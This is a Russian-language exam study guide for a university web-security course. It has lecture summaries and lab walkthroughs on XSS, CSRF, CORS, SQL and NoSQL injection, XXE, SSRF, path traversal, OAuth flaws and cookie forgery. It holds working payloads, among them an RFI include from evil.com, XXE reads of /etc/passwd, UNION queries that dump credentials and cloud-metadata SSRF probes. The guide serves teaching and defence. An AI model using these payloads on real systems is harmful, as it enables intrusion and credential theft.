**Пароли.** История хранения: plaintext → md5 → salt → Argon2id. Атаки: brute-force, spraying, stuffing. Rate limit — по IP, логину, паролю **отдельно**, не по паре (иначе распределённый обход).

**OTP.** SMS/email коды уязвимы к перехвату и флуду. TOTP (Google Authenticator) — код из ключа и времени; окно ±30 сек. HOTP — счётчик. На сервере: не принимать код дважды, лимит попыток.

**MFA bypass (практика).** Иногда можно открыть `/my-account` без прохождения шага 2FA; иногда подменить логин на шаге проверки кода; иногда race — 20 параллельных запросов с одним OTP.

**Magic links.** Вход по ссылке из письма. Токен должен быть длинным, одноразовым, с коротким TTL. Страница «Вы точно хотите войти?» — иначе почтовый превьюер «кликнет» сам.

**Session puzzling.** Одна переменная сессии для «шага 1 логина» и «шага 3 сброса пароля» — атакующий на шаге 1 положил `role=admin`, на шаге 3 приложение прочитало. Защита — поле `context`/`step`, которое нельзя перезаписать из другого flow.

---

## Занятие 4. Аутентификация и авторизация. Часть 3

**О чём была лекция.** SSO; OAuth 2.0/2.1; OIDC; сравнение «производитель vs потребитель» IdP.

**OAuth — это про доступ к данным, не про login напрямую.** Вы даёте приложению **access_token**, чтобы оно читало ваши фото в соцсети, не отдавая пароль. **OIDC** добавляет **id_token** — JWT о том, кто вошёл.

**Authorization Code Flow (основной).** (1) Редирект на IdP. (2) Логин. (3) Редирект назад с `code`. (4) Backend обменивает code на token **с client_secret и PKCE**. Code одноразовый. **Implicit** (token в URL) — устарел, утечки через Referer и history.

**Типичные баги.** `redirect_uri` не сравнивают строго — подставляем свой. Open redirect на легитимном redirect_uri — уводим code/token. Forced linking — привязать свой OAuth к чужому email. Утечка через proxy page.

**Практика.** Пять OAuth-лаб; в Burp смотреть всю цепочку 302. **На экзамене:** нарисовать слова «code → token → API» и где подмена redirect.

---

## Занятие 5. Аутентификация и авторизация. Часть 4

**О чём была лекция.** Модели доступа DAC/MAC/RBAC/ABAC; privilege escalation; directory traversal; IDOR; broken access control.

**IDOR** — Insecure Direct Object Reference: `?id=5` → меняем на `6`, видим чужой профиль. Нет магии — просто нет проверки «этот id принадлежит текущему user».

**Path traversal** — `../../../etc/passwd` в параметре файла. Обходы фильтров: `....//`, encoding, absolute path `/etc/passwd` если фильтр только относительный.

**Broken access control** — зайти на `/admin` без роли; сменить `?role=admin`; отправить DELETE вместо GET; подставить заголовок `X-Original-URL: /admin` на публичный endpoint.

**Рекомендации лекции.** Админку — на отдельный домен и «серый» IP; отдельные учётки админов; не security through obscurity (`/secret-admin-123`).

**Практика.** Много лаб access control + 6 вариантов path traversal. **Server-side экзамен** часто близок к IDOR или traversal.

---

## Занятие 6. Server-side attacks and defenses. Часть 1

**О чём была лекция.** LFR/LFI/RFI; загрузка файлов (4 класса проблем); безопасная отдача файлов пользователям.

**LFR** — прочитать файл как текст (config, passwd). **LFI** — подключить файл как код PHP `include`. **RFI** — include с `http://evil.com/shell.txt`.

**File upload.** Disagreed — upload вообще не планировали (WebDAV). Insecure upload — слабая проверка расширения/MIME. Processing — ImageMagick, zip slip. Delivery — отдать `.html` как inline → XSS всем, кто откроет ссылку.

**Рекомендации.** Отдельный домен для user content; `Content-Disposition: attachment`; `X-Content-Type-Options: nosniff`; не исполнять загруженное в webroot.

**Практика.** Root-Me LFI + PortSwigger upload labs. **Цепочка:** upload webshell → открыть URL → RCE (в учебной среде).

---

## Занятие 7. Server-side attacks and defenses. Часть 2

**О чём была лекция.** Обработка файлов на сервере; XML; XXE; XML bomb; XInclude; XSLT; где встречается XML (docx, svg, soap).

**XXE.** Парсер XML обрабатывает внешние сущности:
```xml
<!DOCTYPE x [ <!ENTITY e SYSTEM "file:///etc/passwd"> ]>
<root>&e;</root>
```
Blind XXE — OOB через parameter entities на Collaborator. **XInclude** — внедрение без DTD в другой XML.

**XML bomb** — billion laughs, DoS через вложенные entities.

**File upload + XXE** — загрузить SVG/docx с payload.

**Защита.** Отключить external entities в libxml; не гонять пользовательский XML на проде без нужды.

**Практика.** Цепочка лаб XXE от простой к blind OOB.

---

## Занятие 8. Server-side attacks and defenses. Часть 3

**О чём была лекция.** SQL vs NoSQL; ACID; типы SQLi; NoSQL operators; Memcached/Redis injection.

**SQLi.** Приложение склеивает строку SQL с вводом. `'` ломает синтаксис. UNION — читать чужие таблицы. Blind — по разнице страниц или `SLEEP`. Second order — payload сохранили, выполнилось позже.

**NoSQL.** Mongo login JSON: `{"$ne":""}` в поле password.

**Redis/Memcached.** CRLF в ключе или значении → вторая команда протокола. Redis `EVAL` с конкатенацией → инъекция Lua.

**Защита.** Prepared statements; ORM; типизация JSON; не конкатенировать в Redis Lua.

**Практика.** 8 SQLi + 3 NoSQL. На экзамене server — SQLi очень вероятен: отработайте UNION и blind time.

---

## Занятие 9. Server-side attacks and defenses. Часть 4

Продолжение SQLi (если разбито по неделям) — углубление в контексты ORDER BY, LIMIT, имена таблиц; хранимые процедуры; ORM не спасает при raw query. См. расширенный раздел SQL в Части IV и VI. Практика — все SQLi лабы из xlsx до Apprentice.

---

## Занятие 10. Server-side attacks and defenses. Часть 5

**О чём была лекция.** HTTP Request Smuggling; ACL как защита от SSRF/smuggling.

**Smuggling.** Front-end и back-end по-разному считают границу тела: `Content-Length` vs `Transfer-Encoding: chunked`. «Хвост» запроса липнет к следующему — вы внедряете запрос в очередь.

**CL.TE.** Front читает CL, back — chunks. После chunk `0` идёт ваш smuggled request.

**SSRF** (связанная тема лаб). Сервер запрашивает ваш URL → 127.0.0.1, metadata, internal Redis.

**Практика.** SSRF лабы + smuggling confirm CL.TE. **Burp:** расширение HTTP Request Smuggler помогает, но на экзамене поймите логику вручную.

---

## Занятие 11. Cross-Domain and Cross-Service Authentication

**О чём была лекция.** Почему внутренние API без user context опасны; SDC; почему не спасает «просто CORS»; OAuth как централизованный контроль; mTLS.

**SDC.** Cookie на auth-домене, короткоживущие project tokens — компрометация одного сервиса не убивает все.

**mTLS.** И клиент, и сервер показывают сертификат — для microservices, не для обычного пользователя в браузере.

**GraphQL (практика).** Один endpoint, много данных; introspection; IDOR в query; CSRF на mutation.

**Business logic (практика).** Доверие к JSON с клиента — цена доставки 0, скидка 8479, итог 1 рубль.

---

## Занятие 12. Other attacks and defenses. Часть 1

**О чём была лекция.** DoS (объём, протокол, приложение); amplification; business logic; начало smuggling.

**DoS.** Не только «много трафика» — Slowloris держит соединения открытыми; HTTP/2 Rapid Reset — много потоков + RST. **Amplification:** маленький DNS запрос → огромный ответ на IP жертвы (spoofing).

**Business logic.** Пример заказа: сервер должен **пересчитывать** цену, а не верить `order_total` из JSON.

**Smuggling лабы** — подтверждение TE/CL differential responses.

---

## Занятие 13. Other attacks and defenses. Часть 2

**О чём была лекция.** Web cache poisoning; content spoofing; phishing; web cache deception; race conditions.

**Cache poisoning.** Ответ зависит от заголовка, которого нет в cache key (например `X-Forwarded-Host`) → всем отдают отравленный JS/XSS.

**Cache deception.** URL `/account/settings.css` кешируется, но сервер отдаёт HTML с личными данными.

**Race.** 50 параллельных «применить купон» — сработает больше раз, чем положено.

---

## Занятие 14. Other attacks and defenses. Часть 3

**О чём была лекция.** Deserialization; криптография «своими руками»; XOR oracle; prototype pollution; **формат экзамена**.

**Deserialization PHP.** `unserialize($_GET['data'])` + `__wakeup` → RCE. Java gadgets. Python pickle `__reduce__`.

**XOR oracle (важно для практики курса).** Cookie `stay-logged-in` шифрует JSON слабым XOR. Два ciphertext двух пользователей → XOR plaintexts. Угадываем JSON, восстанавливаем ключевой блок, подделываем `isAdmin`. **Удалить cookie `session`**, иначе приложение не использует только stay-logged-in.

**Prototype pollution.** `__proto__.isAdmin=true` при merge объектов в Node/JS.

**Экзамен.** 2 теории + 2 практики; Burp; ноутбук; оценка рассуждений.

---

## Как занятия складываются в две практики на экзамене

| Практика на экзамене | Из каких занятий темы |
|----------------------|------------------------|
| **Client-Side** | 0, 1 (+ элементы CORS/JSONP из 0) |
| **Server-Side** | 5–10, 12–14 (traversal, upload, XXE, SQLi, SSRF, smuggling, logic, deser, oracle) |

Теория на экзамене может затронуть **любое** занятие — поэтому Часть VII + словарь в Части VI.

---

# Приложение E. XSS и контексты — объяснение с нуля (ничего не додумывать)

Этот раздел написан для того, чтобы **не оставалось вопросов** после фраз из лекции вроде «контекстное кодирование» или «фильтр угловых скобок».

## E.1. Как браузер читает страницу

Сервер присылает **текст**. Браузер читает его как **рецепт**:

```html
<p>Привет</p>
<a href="https://shop.com">Купить</a>
```

- `<p>...</p>` — абзац с текстом.
- `<a href="...">` — ссылка; **`href`** = куда перейти при клике.

Ваш ввод (поиск, имя, комментарий) иногда **вставляют в этот рецепт**. Если вставили неаккуратно, рецепт меняется: браузер делает не «показать текст», а **выполнить действие** (скрипт, переход по `javascript:`).

## E.2. Зачем запрещают символ `<`

Самый прямой способ вставить свой код — написать **новый тег**:

```html
<script>alert(1)</script>
```

Для этого нужны **угловые скобки** `<` и `>`.

Фильтр «вырезать `<`» пытается сделать так, чтобы пользователь **не мог открыть новый тег**.

**Где это реально помогает:** когда ввод попадает **в текст абзаца**, и без фильтра получилось бы:

```html
<div>Вы искали: <script>...</script></div>
```

**Где это НЕ помогает:** когда ввод попадает **не в текст**, а в **настройку тега** (атрибут `href`, `value`, обработчик события) — там атаке **не нужны** угловые скобки.

## E.3. Что такое «контекст»

**Контекст** = **место в HTML**, куда подставили ввод.

Один и тот же текст `test` безопасен в одном месте и опасен в другом — как одно и то же слово «банк» в фразе «сесть на банк» и «банк закрыт» (разный смысл).

## E.4. Контекст 1: текст внутри страницы (HTML body)

**Пример на сайте:** «Вы искали: **ваш текст**».

**Как в HTML:**

```html
<div>Вы искали: ВАШ_ТЕКСТ</div>
```

**Атака:** ввести `<img src=x onerror=alert(1)>`.

**Защита (контекстное кодирование для HTML):** превратить опасные символы в «безопасный текст»:

| Символ | Заменить на | Зачем |
|--------|-------------|-------|
| `<` | `&lt;` | Чтобы не начался тег |
| `>` | `&gt;` | Чтобы не закрылся тег |
| `"` | `&quot;` | В атрибутах |

Тогда на экране пользователь **увидит** угловые скобки как текст, браузер **не выполнит** тег.

## E.5. Контекст 2: внутри кавычек атрибута

**Пример:** поле ввода в разметке:

```html
<input value="ВАШ_ТЕКСТ">
```

**Атака без `<`:** ввести:

```
" onmouseover="alert(1)" x="
```

**Что получит браузер:**

```html
<input value="" onmouseover="alert(1)" x="">
```

Кавычка **закрыла** `value`, дальше — **новый атрибут** `onmouseover`, который запускает JS при наведении.

**Почему фильтр `<` не спас:** угловых скобок нет, но есть **кавычка** — она ломает структуру атрибута.

**Защита:** кодировать кавычки в значении атрибута; всегда оборачивать value в кавычки; не разрешать имена атрибутов `on*` от пользователя.

## E.6. Контекст 3: `href` и `javascript:` — главный вопрос экзамена

### Что такое `href`

`href` — **не текст на экране**, а **куда браузер пойдёт при клике**.

Обычно:

```html
<a href="https://google.com">Поиск</a>
```

### Что такое `javascript:`

В `href` браузер понимает не только адреса сайтов, но и специальные «протоколы». Один из них:

```html
<a href="javascript:alert(1)">Нажми</a>
```

Смысл: **при клике выполни JavaScript**, а не открывай сайт.

**В этом payload нет символов `<` и `>`.** Фильтр «запретить угловые скобки» его **пропустит**.

### Как это связано с пользовательским вводом

Сайт собирает ссылку из вашего ввода:

```html
<a href="ВАШ_ВВОД">Перейти</a>
```

Вы вводите (в поле «URL» или «сайт»):

```
javascript:alert(1)
```

Сервер не нашёл `<` → фильтр молчит. HTML:

```html
<a href="javascript:alert(1)">Перейти</a>
```

На экране — обычная ссылка «Перейти». Жертва кликает → выполняется **ваш JS**.

### Что такое «контекстное кодирование» именно для `href`

Это **не** `&lt;` для угловых скобок. Для ссылок правила другие:

1. Разрешать только нормальные URL (`https://...`).
2. **Запрещать** `javascript:`, `data:` и прочее, что не ведёт на сайт.
3. Проверять URL после сборки (whitelist доменов).
4. При необходимости — URL-encoding (`%20` и т.д.).

**Итог одной фразой для экзамена:**

> Фильтр `<` защищает от вставки **новых HTML-тегов**. В `href` атака строится через **подмену адреса ссылки** на `javascript:...`, без угловых скобок. Поэтому нужны **разные правила для разных мест** — это и есть контекстное кодирование.

## E.7. Контекст 4: внутри JavaScript на странице

```html
<script>
  var name = 'ВАШ_ВВОД';
</script>
```

**Атака:** ввести `'; alert(1)//` — закрыть строку, выполнить код, остальное закомментировать.

**Защита:** кодирование для JS-строк (`\x27` для кавычки и т.д.); лучше — **не вставлять** пользователя в inline-скрипт.

## E.8. Сводка: один фильтр vs контекст

```
Фильтр только "<"  →  режет:  <script>, <img>, ...
                     →  НЕ режет:  javascript:alert(1) в href
                                 " onmouseover=... в атрибуте
                                 ';alert(1)// в JS-строке

Контекстное кодирование  →  для каждого места свои правила
```

## E.9. Мини-чеклист в Burp (XSS)

1. Нашёл отражение ввода в Response.
2. Смотрю **слева и справа** от отражения: внутри тега? в кавычках? в `href=`?
3. Выбираю payload **под контекст** (таблица в Части II).
4. Если `<` режут — пробую **другой контекст** (href, атрибут), а не только `<svg>`.
5. В отчёте пишу: тип XSS + контекст + что отправил + что в ответе.

---

# Приложение F. Остальные темы курса — с нуля (чтобы ничего не додумывать)

Краткие «уроки для чайников» по всему, что встречается в курсе. Читайте по мере появления термина.

## F.1. Cookie — что это

**Cookie** — маленькая **записка**, которую сервер просит браузер **хранить** и **присылать обратно** с каждым запросом к этому сайту.

Пример: после логина сервер отвечает:

```
Set-Cookie: session=abc123
```

Браузер сохраняет. Следующий запрос:

```
Cookie: session=abc123
```

Сервер понимает: «это тот же пользователь». **Кто украл cookie — тот часто становится «вы»** для сервера (если нет других проверок).

**HttpOnly** — JavaScript на странице **не может прочитать** эту cookie (защита от XSS-кражи). **Secure** — только по HTTPS. **SameSite** — ограничить отправку cookie с **чужих** сайтов (помогает против CSRF, но не всегда на 100%).

## F.2. Сессия

**Сессия** — «сеанс работы» на сайте после логина. На сервере хранится: `session abc123 → пользователь Мария`. В браузере — только id в cookie. **Logout** — сервер удаляет запись.

## F.3. SOP (Same-Origin Policy) — простыми словами

**Origin** = протокол + домен + порт. Пример: `https://bank.com`.

**Правило SOP:** JavaScript с сайта `https://bank.com` **не может читать** содержимое страницы `https://evil.com` (другой origin).

**Но:** с `bank.com` можно **отправить** запрос на `evil.com` (картинка, форма) — просто **прочитать ответ** скриптом нельзя. Cookie при этом **могут уехать** — отсюда CSRF.

## F.4. CORS — зачем и чем опасен

**CORS** — способ сервера **разрешить** чужому сайту **прочитать** ответ API.

Без CORS: скрипт с `evil.com` сделал `fetch('https://bank.com/api')` — браузер **заблокирует чтение** ответа (SOP).

С **ошибкой** на bank.com: сервер отвечает `Access-Control-Allow-Origin: https://evil.com` + `Allow-Credentials: true` → скрипт на evil.com **прочитает** ваши данные с cookie.

**На экзамене:** CORS — не «дыра в SOP», а **намеренное ослабление**; опасно, если разрешить **любой** Origin.

## F.5. CSRF — с нуля

**Ситуация:** вы залогинены на `bank.com`. Открыли `evil.com`. Там невидимая форма:

```html
<form action="https://bank.com/transfer" method="POST">
  <input name="to" value="hacker">
  <input name="sum" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

Браузер **сам** отправит POST на bank.com **с вашими cookies** — bank думает, что это вы.

**Это не XSS:** код выполняется на **evil.com**, не на bank.com. Банк получил **настоящий** запрос от вашего браузера.

**Защита:** секретный **CSRF-токен** в форме, которого evil не знает; SameSite cookie; проверка Referer (слабее).

## F.6. SQL injection — с нуля

**Нормально:** сервер собирает запрос:

```sql
SELECT * FROM users WHERE name = 'Мария'
```

**Плохо:** имя берут из URL и **склеивают строку**:

```sql
SELECT * FROM users WHERE name = '' OR '1'='1'
```

Если вы ввели `' OR '1'='1` — условие **всегда истинно** → сервер может отдать **всех** пользователей или пустить без пароля.

**Кавычка `'`** — частый тест: сломался ответ? → возможна SQLi.

**Защита:** **prepared statements** (`?` вместо склейки) — ввод **никогда** не становится частью «кода» SQL.

## F.7. IDOR — с нуля

Сайт показывает заказ: `/order/105`. Вы меняете на `/order/106` и видите **чужой** заказ. Сервер **не проверил**, что заказ 106 **ваш**. Это не взлом БД — просто **нет проверки прав** на объект.

## F.8. Path traversal — с нуля

Сервер отдаёт файл: `download?file=report.pdf`. Внутри он открывает папку + имя файла. Если ввести `../../../etc/passwd` — программа «поднимается» по папкам и читает **системный** файл. Защита: жёсткая папка + проверка, что путь не вышел за неё.

## F.9. SSRF — с нуля

Вы даёте сайту URL: «скачай картинку по этой ссылке». Подставляете `http://127.0.0.1/admin` — **сервер** (не вы) стучится во **внутреннюю** сеть, куда с интернета не зайти. Опасно: metadata облака, внутренние админки.

## F.10. JWT — с нуля

Три части в base64, разделены точками: **заголовок.payload.подпись**.

В payload текстом: `{"user":"admin"}`. Подпись — чтобы нельзя было **подменить** без секретного ключа.

**Атаки курса:** `alg:none` (убрать проверку подписи); слабый секрет (подобрать); подмена RS256 на HS256.

## F.11. XXE — с нуля

XML может содержать «включи файл с диска»:

```xml
<!DOCTYPE x [ <!ENTITY e SYSTEM "file:///etc/passwd"> ]>
<root>&e;</root>
```

Если парсер это разрешает — сервер **прочитает файл** и может вставить в ответ.

## F.12. Burp Suite — что есть что (без жаргона)

| Вкладка | Зачем вам |
|---------|-----------|
| Proxy | Поймать запрос браузера, изменить, отправить дальше |
| HTTP history | Список всех запросов — **главное место поиска** |
| Repeater | Один запрос крутить снова и снова (меняете параметр → Send) |
| Intruder | Много попыток подряд (пароли, перебор) |
| Decoder | Перекодировать URL/base64 |

**Типичный день:** сайт → history → правый клик → Send to Repeater → меняете → смотрите Response.

## F.13. Что значит «на экзамене важен ход мыслей»

Не обязательно «взломать до конца». Нужно **вслух или письменно**:

1. Что увидели в Burp.
2. Какую уязвимость **подозреваете** и **почему**.
3. Что **изменили** в запросе.
4. Что **ответил** сервер.
5. **Вывод** (риск для пользователя/сервера).

Даже если payload не сработал — опишите логику; за это ставят баллы.

---

## Приложение A. Развёрнутые сценарии «как в лабе, шаг за шагом»

Этот раздел — **самый практичный для экзамена**. Представьте, что вы садитесь с Burp перед незнакомым сайтом. Не «угадываете» уязвимость, а ведёте дневник.

### Сценарий A1. Client-side: отражённый XSS (reflected)

**Ситуация.** После поиска в URL `?q=test` слово test появляется на странице.

1. **Наблюдение.** В Burp History находите GET `/search?q=test`. В Response видите `You searched for: test` без кодирования угловых скобок.
2. **Гипотеза.** Reflected XSS в HTML body — браузер интерпретирует теги.
3. **Проверка.** В Repeater: `q=<img src=x onerror=alert(1)>`. Send. В ответе тег не экранирован → при открытии в браузере сработает alert (на экзамене достаточно показать отсутствие `&lt;` в ответе и объяснить).
4. **Углубление.** Если фильтр `<script>` — пробуете `<svg onload=alert(1)>`. Если кодируют **все** `<` в ответе — не застревайте: откройте **Приложение E.6** — возможно, ввод попал в `href`, и нужен `javascript:alert(1)` (угловых скобок там нет).
5. **Вывод.** «Отсутствует HTML-encoding пользовательского ввода в теле страницы → reflected XSS → возможна кража сессии без HttpOnly / действия от имени пользователя». Если контекст был href — скажите отдельно: «фильтр угловых скобок не применим, опасность в протоколе javascript:».

**Что говорить преподавателю.** Назовите **тип** (reflected), **контекст** (HTML body), **sink** (вывод в HTML), **payload** и **доказательство** (сырой ответ в Burp).

### Сценарий A2. Client-side: CSRF смена email

**Ситуация.** В личном кабинете форма POST `/my-account/change-email` с полем `email` и скрытым `csrf`.

1. Залогиньтесь, отправьте форму легитимно — сохраните запрос в Repeater.
2. Удалите cookie сессии из Repeater **или** откройте приватное окно — убедитесь, что без сессии 401.
3. Верните cookie жертвы (на лабе — у вас одна сессия; на экзамене описываете гипотетически).
4. Уберите `csrf` / замените метод на GET / подставьте csrf из cookie — по одной лабе курса.
5. PoC: HTML на evil.com с auto-submit form — «жертва зайдёт → запрос уйдёт с её cookies».

**Вывод.** CSRF возможен, потому что сервер не проверяет origin токена / метод / Referer должным образом.

### Сценарий A3. Client-side: CORS утечка API

1. Легитимный запрос к `/accountDetails` с cookie — в ответе JSON с данными.
2. Добавьте `Origin: https://evil.com`.
3. Если ответ содержит `Access-Control-Allow-Origin: https://evil.com` и `Access-Control-Allow-Credentials: true` — браузер на evil.com может прочитать JSON через `fetch(..., {credentials:'include'})`.
4. Объясните SOP: без CORS JS не прочитал бы; с misconfig — прочитает.

### Сценарий B1. Server-side: SQL injection (UNION)

**Ситуация.** `?category=Gifts` — страница списка товаров.

1. `category=Gifts'` — ошибка SQL или пустой результат → есть инъекция в строковом контексте.
2. `category=Gifts'--` — комментарий остатка запроса (пробел после `--` в MySQL).
3. `' ORDER BY 1--`, `ORDER BY 2--` … до ошибки — число колонок.
4. `' UNION SELECT NULL,NULL--` — подбор типов.
5. `' UNION SELECT username,password FROM users--` — данные в ответе.

**Вывод.** Конкатенация SQL + отсутствие параметризации → чтение таблицы users.

### Сценарий B2. Server-side: IDOR

1. `/api/orders/123` — ваш заказ.
2. `/api/orders/124` — чужой, но 200 OK с телом → IDOR.
3. Объясните: аутентификация есть, **авторизации** на объект нет.

### Сценарий B3. Server-side: SSRF

1. `POST /product/stock` body `{"stockApi":"http://stock.weliketoshop.net:8080/product/stock/check?productId=1"}`.
2. Замените host на Collaborator — hit в Collaborator → SSRF подтверждён.
3. `http://127.0.0.1`, `http://169.254.169.254/` — внутренняя разведка.

### Сценарий B4. Server-side: path traversal

1. `/image?filename=1.jpg` → нормальная картинка.
2. `filename=../../../etc/passwd` → текст passwd или ошибка, но отличная от «файл не найден».
3. Обход: `....//....//etc/passwd` если фильтр `../`.

### Сценарий B5. Encryption oracle (stay-logged-in)

1. Войти как `wiener`, сохранить `stay-logged-in` и `session`.
2. Войти как `carlos`, второй ciphertext.
3. **Удалить `session`** из запроса к `/my-account` (критично!).
4. XOR ciphertexts, восстановить структуру JSON, подделать admin, подставить cookie.
5. Объяснить XOR: повторяющийся ключ, `c1 XOR c2 = p1 XOR p2`.

---

## Приложение B. Теория устно — развёрнутые ответы-заготовки

**«Что такое SOP?»**  
Same-Origin Policy — правило браузера: JavaScript с одного сайта не может читать DOM другого, если не совпадают протокол, хост и порт. Это защита от кражи данных через скрипты. Исключения: можно встраивать ресурсы и отправлять запросы, но не всегда читать ответы. CORS — явное разрешение читать ответ.

**«Чем CSRF отличается от XSS?»**  
XSS выполняет **чужой код в контексте сайта** — крадёт DOM, cookie (без HttpOnly), действует как пользователь изнутри. CSRF **не выполняет код** на сайте жертвы — заставляет **браузер отправить запрос**, который браузер сам обогащает cookies. Защиты разные: XSS — encoding + CSP; CSRF — токены + SameSite.

**«Чем SQLi отличается от NoSQLi?»**  
SQLi ломает **текстовый** SQL кавычками и UNION. NoSQLi ломает **структуру документа** (JSON): операторы `$ne`, `$gt` вместо строки пароля. В обоих случаях ввод стал частью запроса к БД без разделения данные/код.

**«Что такое SSRF?»**  
Server-Side Request Forgery — вы заставляете **сервер** сделать HTTP (или другой) запрос туда, куда он имеет доступ (внутренняя сеть), а вы — нет. Опасно из-за metadata, localhost admin, Redis без пароля.

**«Что такое request smuggling?»**  
Два HTTP-узла по-разному понимают длину тела запроса (CL vs TE). Хвост одного запроса становится началом следующего — можно внедрить запрос в очередь другого пользователя или обойти ACL front-end.

---

## Приложение C. Словарь «с нуля» — все термины курса

| Термин | Простое объяснение |
|--------|-------------------|
| Origin | Схема + домен + порт сайта |
| Preflight | OPTIONS-запрос перед «сложным» CORS |
| Sink | Место в коде, куда попадают данные и где они опасны |
| Source | Откуда данные пришли (URL, storage) |
| Prepared statement | SQL с `?` — параметры не склеиваются как код |
| UNION | Объединить результат своего SELECT с чужим запросом |
| Blind SQLi | Без данных в ответе — только true/false или время |
| OOB | Out-of-band — ответ через DNS/HTTP на внешний сервер |
| Gadget chain | Цепочка классов при десериализации для RCE |
| Cache key | Набор полей, по которым кэш различает ответы |
| Unkeyed input | Заголовок влияет на ответ, но не в ключе кэша |
| TOCTOU | Между проверкой и использованием ресурс успели изменить |
| mTLS | TLS, где клиент тоже показывает сертификат |
| PKCE | Защита OAuth code от перехвата на mobile |
| ID token | JWT OIDC о факте входа |
| Access token | Токен для вызова API ресурса |

---

## Приложение D. План чтения на 2–3 недели (полгода курса за один файл)

| Неделя | Читать | Параллельно лабы |
|--------|--------|------------------|
| 1 | Часть I + Занятия 0–1 + Burp | CORS, open redirect, 2 XSS, 1 CSRF |
| 2 | Занятия 2–5 + Часть III | JWT×3, 2FA, 2 OAuth, 2 access control |
| 3 | Занятия 6–8 + Часть IV | traversal, upload, XXE, NoSQL |
| 4 | Занятия 9–10 + SQLi/SSRF разделы | все SQLi apprentice, 2 SSRF |
| 5 | Занятия 11–14 + Часть V | smuggling, cache, race, deser, oracle |
| 6 | Часть VI + Приложения A–D | повтор слабых тем, mock-отчёты |

**Оценка времени.** Полное чтение файла ~8–12 часов; с лабами ~40–60 часов — это и есть объём полугодового курса в сжатом виде.

---

## Сводная таблица: где искать уязвимость в запросе

| Симптом в Burp | Куда копать |
|----------------|-------------|
| Отражение в HTML/JS | XSS, иногда SSTI реже |
| 302 + параметр url | Open redirect |
| API + ACAO отражает Origin | CORS |
| callback= в JSON API | JSONP |
| POST меняет данные без токена | CSRF |
| ?file= ?path= | LFI / traversal |
| Upload multipart | File upload |
| Content-Type: application/xml | XXE |
| JSON login | NoSQL |
| Ошибка SQL | SQLi |
| url= fetch import | SSRF |
| CL и TE вместе | Smuggling |
| Длинная hex cookie | Crypto / deserialize |
| ?id= UUID/число | IDOR |

Используйте таблицу как маршрут, не как чеклист «всё подряд» — на экзамене времени ограничено, идите от наблюдения.

## Заключение: как связать семестр в одну картину

Безопасность веб-приложений — это не набор «трюков», а **цепочки доверия**. Браузер доверяет cookies → CSRF и XSS бьют по этому доверию. Сервер доверяет параметрам → injection и IDOR. Прокси доверяют длине HTTP-тела → smuggling. Разработчик доверяет клиентскому JSON → business logic. Криптография без экспертизы → oracle на cookie.

За полгода вы прошли путь от CIA и HTTP до OAuth и GraphQL. Client-side учит: **не давать чужому коду и сайтам действовать от имени пользователя**. Server-side учит: **не давать пользователю стать синтаксисом запроса или путём к файлу**. Cross-domain и ACL учат: **не давать одному скомпрометированному сервису рулить всей компанией**.

Перед экзаменом: один раз пройдите client-лабу (XSS или CSRF) и одну server (SQLi или SSRF) с записью отчёта по пяти пунктам из раздела Burp. Прочитайте Часть VI вслух — формулировки для устной теории. Удачи на экзамене в МГТУ.

**Рекомендуемый план на неделю до экзамена:** день 1–2 — Часть I–II + client лабы; день 3–4 — Часть III + JWT/OAuth/IDOR; день 5–6 — Часть IV (SQLi, SSRF, upload); день 7 — Часть V (smuggling, cache, oracle) + Часть VI. Каждый день — минимум одна отработанная лаба с письменным отчётом в три–пять предложений. Так вы повторите не только теорию, но и мышление, которое проверяют преподаватели на практике.

Файл `_build_podgotovka.py` в каталоге курса можно запустить повторно после правок PDF — он пересоберёт этот учебник из шаблонов. Держите Burp и браузер с одним профилем прокси, чтобы на экзамене не терять время на настройку. Сохраните экспорт CA Burp в отдельную папку на рабочем столе.

